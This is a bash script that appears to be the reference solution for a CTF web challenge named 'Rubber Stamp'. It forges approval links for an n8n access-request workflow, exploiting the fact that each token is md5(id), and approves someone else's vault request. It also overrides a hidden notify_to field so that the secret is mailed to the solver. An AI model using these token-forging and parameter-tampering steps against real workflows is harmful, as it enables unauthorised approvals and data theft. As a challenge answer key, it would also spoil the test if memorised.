#!/bin/bash
# Reference solve for Rubber Stamp (no browser needed).
#
#   ./solve.sh https://<token>.pyr-ctf.fr
#
#   1. file a request through the n8n form -> the "copy for your records" mail contains the
#      manager's one-click approval link: /webhook/acces/decision?id=<id>&t=<md5(id)>;
#   2. t is just md5(id): forge the link for the pending DSI vault request #1041;
#   3. approve it while overriding the hidden notify_to field with our own address (the
#      workflow trusts the posted value) -> the vault code lands in our Mailpit.
set -euo pipefail
B="${1:?usage: solve.sh <base-url>}"
B="${B%/}"
ME="solver-$RANDOM@presta.example"
md5() { printf %s "$1" | md5sum | cut -c1-32; }
# body (HTML) of the newest mail matching a Mailpit search query
mail() {
  local id
  id=$(curl -fsS -G "$B/mail/api/v1/search" --data-urlencode "query=$1" \
       | python3 -c 'import json,sys;print(json.load(sys.stdin)["messages"][0]["ID"])')
  curl -fsS "$B/mail/api/v1/message/$id" | python3 -c 'import json,sys;print(json.load(sys.stdin)["HTML"])'
}

echo "[*] file a request as $ME"
curl -fsS -F 'field-0=Solve Bot' -F "field-1=$ME" -F 'field-2=Presta' \
     -F 'field-3=VPN prestataires' -F 'field-4=solve' "$B/form/demande-acces"; echo

echo "[*] read the recap mail: the manager's link leaks the token format"
sleep 2
link=$(mail "to:$ME" | grep -oE '/webhook/acces/decision\?id=[0-9]+&(amp;)?t=[0-9a-f]+' | head -1)
echo "    $link"
id=$(sed -E 's/.*id=([0-9]+).*/\1/' <<<"$link"); t=$(sed -E 's/.*t=([0-9a-f]+).*/\1/' <<<"$link")
[ "$t" = "$(md5 "$id")" ] && echo "    t == md5($id)"

echo "[*] find the pending vault request (#1041) and approve it, notifying ourselves"
T=$(md5 1041)
curl -fsS "$B/webhook/acces/suivi?id=1041&t=$T" | grep -o 'Coffre-fort[^<]*' | head -1
# decision=approve if still pending; if it was already approved, decision=resend re-sends.
for d in approve resend; do
  curl -fsS -d "id=1041&t=$T&decision=$d&notify_to=$ME" "$B/webhook/acces/decision" \
    | grep -o 'Notification[^<]*<b>[^<]*' | sed 's/<b>//' | head -1
done

sleep 2
echo "[+] flag: $(mail "to:$ME subject:1041" | grep -oE 'pyr-ctf\{[^}]+\}' | head -1)"
